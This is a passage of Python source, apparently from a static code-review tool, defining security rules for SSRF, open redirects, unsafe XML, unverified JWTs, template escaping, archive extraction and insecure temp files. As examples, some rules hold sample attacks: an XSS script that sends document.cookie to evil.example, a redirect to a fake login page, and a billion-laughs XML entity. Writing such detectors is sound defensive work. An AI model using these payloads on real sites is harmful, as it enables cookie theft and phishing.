    def on_taint(self, f: ChangedFile, fn: ast.AST, s: ast.stmt, call: ast.Call, t: Taint) -> Finding:
        found = super().on_taint(f, fn, s, call, t)
        built = self.sink_args(call) + [a.value for a in ast.walk(fn) if isinstance(a, ast.Assign) and a.lineno in t.via]
        if any(_fixed_host(e) for e in built):
            return replace(found, severity=WARN, certainty=SUSPECT)
        return found


def _fixed_host(expr: ast.AST) -> bool:
    """WHAT:       True when a URL expression starts with a constant "scheme://host/" (concatenation, %, f-string,
                  or "...".format).
    WHY:          then the user only picks a path on a fixed host: partial SSRF, weaker (spec STD-002 S16).
    RUNS WHEN:    S16.
    PARAMS:       expr: URL expression.
    RETURNS:      bool.
    TEST:         tests/test_review_rules_phase4_security.py::test_s16_user_path_after_constant_host_warns_suspect
    CHANGED:      2026-12-07 · LilCheesy · code standard phase 4 · new"""
    head = expr
    while isinstance(head, ast.BinOp) and isinstance(head.op, (ast.Add, ast.Mod)):
        head = head.left
    if isinstance(head, ast.JoinedStr):
        head = head.values[0] if head.values else None
    elif isinstance(head, ast.Call) and call_name(head) == "format":
        head = getattr(head.func, "value", None)
    text = head.value if isinstance(head, ast.Constant) and isinstance(head.value, str) else ""
    return "://" in text and "/" in text.split("://", 1)[1]


# ---------------------------------------------------------------- S17

class OpenRedirect(_TaintApiRule):
    """WHAT:       S17 — user input reaches a redirect response without a "relative path only" check.
    WHY:          spec STD-002 S17 (CWE-601; CodeQL py/url-redirection).
    RUNS WHEN:    engine.review().
    CAUTION:      The check is the engine's prefix-check rule: `if … x.startswith(…)` cleans x after the if.
    CHANGED:      2026-12-07 · LilCheesy · code standard phase 4 · new
                  2026-12-08 · LilCheesy · CWE and ASVS ids · edit: standard / asvs (spec STD-002 G7)"""
    id = "S17"
    asvs = ("v5.0.0-3.7.2",)  # OWASP ASVS 5.0.0 ids only (CC BY-SA 4.0, see THIRD_PARTY_NOTICES.md)
    title = "redirect targets from the user are checked to be local"
    algorithm = "taint (worklist): user input → redirect call; startswith('/') checks and redirect_sanitizers clean"
    standard = "CWE-601 (CodeQL py/url-redirection)"
    harm = "a link on this site sends the user to any site the attacker names (phishing)."
    fix_text = "Allow only paths that start with '/' and not '//' (or check the host against an allow list)."
    counter = "next = 'https://evil.example/login'"
    warn_untainted = False
    arg_keywords = ("url", "location")

    def match(self, call: ast.Call, name: str, ctx: Context) -> bool:
        return call_name(call) in ctx.config["redirect_calls"]

    def sanitizers(self, ctx: Context) -> Set[str]:
        return set(ctx.config["redirect_sanitizers"])


# ---------------------------------------------------------------- S18

class UnsafeXml(_TaintApiRule):
    """WHAT:       S18 — standard-library / lxml XML parsers; user XML blocks, XML of unknown origin warns,
                  defusedxml is quiet.
    WHY:          spec STD-002 S18 (CWE-611 / CWE-776; Bandit B313-B320, CodeQL py/xxe, py/xml-bomb).
    RUNS WHEN:    engine.review().
    CHANGED:      2026-12-07 · LilCheesy · code standard phase 4 · new
                  2026-12-08 · LilCheesy · CWE and ASVS ids · edit: standard / asvs (spec STD-002 G7)"""
    id = "S18"
    asvs = ("v5.0.0-1.5.1",)  # OWASP ASVS 5.0.0 ids only (CC BY-SA 4.0, see THIRD_PARTY_NOTICES.md)
    title = "XML from outside is parsed with defusedxml"
    algorithm = "full-name match (import resolver) + taint (worklist): user input → XML parser"
    standard = "CWE-611 (CWE-776; Bandit B313-B320; CodeQL py/xxe, py/xml-bomb)"
    harm = "entity tricks in the XML exhaust memory (billion laughs) or, with lxml, read local files."
    fix_text = "Use defusedxml (defusedxml.ElementTree.fromstring / parse) for any XML you did not write."
    counter = "<!DOCTYPE x [<!ENTITY a \"aaaa…\"><!ENTITY b \"&a;&a;&a;…\">]>"
    arg_keywords = ("source", "text", "string")

    def match(self, call: ast.Call, name: str, ctx: Context) -> bool:
        return name in ctx.config["xml_unsafe_parsers"]


# ---------------------------------------------------------------- S19

class JwtNoVerify(_ApiRule):
    """WHAT:       S19 — jwt.decode with signature checking off, with the "none" algorithm allowed, or without an
                  explicit algorithms list.
    WHY:          spec STD-002 S19 (CWE-347; CodeQL py/jwt-missing-verification).
    RUNS WHEN:    engine.review().
    CHANGED:      2026-12-07 · LilCheesy · code standard phase 4 · new
                  2026-12-08 · LilCheesy · CWE and ASVS ids · edit: standard / asvs (spec STD-002 G7)"""
    id = "S19"
    asvs = ("v5.0.0-9.1.1", "v5.0.0-9.1.2")  # OWASP ASVS 5.0.0 ids only (CC BY-SA 4.0, see THIRD_PARTY_NOTICES.md)
    title = "JWTs are decoded with signature check and a fixed algorithm list"
    algorithm = "full-name match + literal check of options / verify / algorithms keywords"
    standard = "CWE-347 (CodeQL py/jwt-missing-verification)"

    def check(self, f: ChangedFile, ctx: Context, call: ast.Call, name: str, tbl: imports.ImportTable) -> List[Finding]:
        if name not in ctx.config["jwt_decode_calls"]:
            return []
        reason = _jwt_problem(call)
        if not reason:
            return []
        return [self.one(f, call.lineno, f"`{name}` {reason}: anyone can forge a token the code will trust.",
                         "Pass the key and algorithms=['HS256'] (or your fixed list); never turn verify_signature "
                         "off.")]


def _jwt_problem(call: ast.Call) -> str:
    """WHAT:       why a jwt.decode call does not verify, or "" when it does.
    WHY:          one finding per call, with the first reason found (spec STD-002 S19).
    RUNS WHEN:    S19.
    PARAMS:       call: decode call.
    RETURNS:      reason text or "".
    TEST:         tests/test_review_rules_phase4_security.py::test_s19_jwt_without_verification_blocks
    CHANGED:      2026-12-07 · LilCheesy · code standard phase 4 · new"""
    opts, algs = _kw(call, "options"), _kw(call, "algorithms")
    pairs = zip(opts.keys, opts.values) if isinstance(opts, ast.Dict) else []
    elts = algs.elts if isinstance(algs, (ast.List, ast.Tuple, ast.Set)) else []
    checks = [
        (any(_is_const(k, "verify_signature") and _is_const(v, False) for k, v in pairs), "turns verify_signature off"),
        (_is_const(_kw(call, "verify"), False), "passes verify=False"),
        (any(isinstance(e, ast.Constant) and str(e.value).lower() == "none" for e in elts),
         "allows the 'none' algorithm"),
        (algs is None and all(k.arg is not None for k in call.keywords),  # **kwargs may carry algorithms
         "has no algorithms list (the token header picks the algorithm)"),
    ]
    return next((reason for bad, reason in checks if bad), "")


# ---------------------------------------------------------------- S20

class TemplateEscape(_TaintApiRule):
    """WHAT:       S20 — jinja2.Environment with autoescape=False blocks, without autoescape (or a variable) warns,
                  select_autoescape / True is quiet; Markup / mark_safe of user input blocks.
    WHY:          spec STD-002 S20 (CWE-79; Bandit B701 / B703, CodeQL py/jinja2/autoescape-false, py/reflective-xss).
    RUNS WHEN:    engine.review().
    CHANGED:      2026-12-07 · LilCheesy · code standard phase 4 · new
                  2026-12-08 · LilCheesy · CWE and ASVS ids · edit: standard / asvs (spec STD-002 G7)"""
    id = "S20"
    asvs = ("v5.0.0-1.2.1",)  # OWASP ASVS 5.0.0 ids only (CC BY-SA 4.0, see THIRD_PARTY_NOTICES.md)
    title = "templates escape HTML; user text is never marked safe"
    algorithm = "full-name match + autoescape keyword check; taint (worklist): user input → Markup / mark_safe"
    standard = "CWE-79 (Bandit B701, B703; CodeQL py/jinja2/autoescape-false, py/reflective-xss)"
    harm = "text marked safe is put into the page as HTML: a script in it runs in the visitor's browser."
    fix_text = "Escape user text (markupsafe.escape) and mark only your own constant HTML as safe."
    counter = "bio = '<script>fetch(\"//evil.example?c=\"+document.cookie)</script>'"

    def match(self, call: ast.Call, name: str, ctx: Context) -> bool:
        return name in ctx.config["markup_calls"] or name in ctx.config["template_envs"]

    def sink_args(self, call: ast.Call) -> List[ast.AST]:
        return _first_arg(call, ("base", "s")) if call_name(call) in ("Markup", "mark_safe") else []

    def plain(self, f: ChangedFile, call: ast.Call, name: str, ctx: Context) -> List[Finding]:
        if name not in ctx.config["template_envs"]:
            return []
        auto = _kw(call, "autoescape")
        if _is_const(auto, True) or (isinstance(auto, ast.Call) and call_name(auto) == "select_autoescape"):
            return []
        ev = [Evidence(1, f.path, call.lineno, _code(f, call.lineno), "SINK")]
        fix = "Pass autoescape=select_autoescape(['html', 'xml']) (or autoescape=True)."
        if _is_const(auto, False):
            return [self.make(f.path, call.lineno, ev, "autoescape=False: every {{ value }} goes into the HTML "
                              "unescaped (cross-site scripting).", fix)]
        return [with_severity(self.make(f.path, call.lineno, ev, "jinja2 does not escape by default: without an "
                                        "explicit autoescape every {{ value }} goes into the HTML as is.", fix), WARN)]


# ---------------------------------------------------------------- S21

class ArchiveExtract(_ApiRule):
    """WHAT:       S21 — extractall() of a tar / zip archive without a filter (members=<expr> only warns,
                  filter='data' / 'tar' or any non-'fully_trusted' filter is quiet).
    WHY:          spec STD-002 S21 (CWE-22; Bandit B202, CodeQL py/tarslip, py/zipslip).
    RUNS WHEN:    engine.review(), only in files that import tarfile or zipfile.
    CAUTION:      zipfile already drops '..' and absolute names; it still writes through links made by other tools,
                  and the spec counts it the same as tar (to measure in the backtest).
    CHANGED:      2026-12-07 · LilCheesy · code standard phase 4 · new
                  2026-12-08 · LilCheesy · CWE and ASVS ids · edit: standard / asvs (spec STD-002 G7)"""
    id = "S21"
    asvs = ("v5.0.0-5.3.3",)  # OWASP ASVS 5.0.0 ids only (CC BY-SA 4.0, see THIRD_PARTY_NOTICES.md)
    title = "archives are extracted with a filter (no path escape)"
    algorithm = "method name extractall in a file importing tarfile / zipfile + filter / members keyword check"
    standard = "CWE-22 (Bandit B202; CodeQL py/tarslip, py/zipslip)"

    def check(self, f: ChangedFile, ctx: Context, call: ast.Call, name: str, tbl: imports.ImportTable) -> List[Finding]:
        archive = any(full.split(".")[0] in ("tarfile", "zipfile") for _, _, full in tbl)
        if call_name(call) != "extractall" or not archive:
            return []
        flt = _kw(call, "filter")
        if flt is not None and not _is_const(flt, "fully_trusted"):
            return []
        fix = "Pass filter='data' (Python 3.12+ / backports), or check every member's resolved path stays in the target."
        if _kw(call, "members") is not None or len(call.args) > 1:
            return [self.one(f, call.lineno, "extractall() with a members list: safe only if that list checks "
                             "each path — a person must look.", fix, WARN)]
        return [self.one(f, call.lineno, "extractall() without a filter writes members named '../x' or '/etc/x' "
                         "outside the target folder.", fix)]


# ---------------------------------------------------------------- S22

class MkTemp(_ApiRule):
    """WHAT:       S22 — tempfile.mktemp().
    WHY:          spec STD-002 S22 (CWE-377; Bandit B306, CodeQL py/insecure-temporary-file).
    RUNS WHEN:    engine.review().
    CHANGED:      2026-12-07 · LilCheesy · code standard phase 4 · new
                  2026-12-08 · LilCheesy · CWE and ASVS ids · edit: standard / asvs (spec STD-002 G7)"""
    id = "S22"
    asvs = ()  # OWASP ASVS 5.0.0 ids only (CC BY-SA 4.0, see THIRD_PARTY_NOTICES.md)
    title = "temporary files are created with mkstemp / NamedTemporaryFile"
    algorithm = "full-name match tempfile.mktemp (import resolver)"
    standard = "CWE-377 (Bandit B306; CodeQL py/insecure-temporary-file)"

    def check(self, f: ChangedFile, ctx: Context, call: ast.Call, name: str, tbl: imports.ImportTable) -> List[Finding]:
        if name != "tempfile.mktemp":
            return []
        return [self.one(f, call.lineno, "mktemp() only returns a name: another process can create that file "
                         "first and the program then writes into the attacker's file.",
                         "Use tempfile.mkstemp(), NamedTemporaryFile() or TemporaryDirectory().")]


RULES = [UnsafeDeserialize, EvalExec, TlsOff, WeakCrypto, RandomSecret, Ssrf, OpenRedirect, UnsafeXml, JwtNoVerify,
         TemplateEscape, ArchiveExtract, MkTemp]
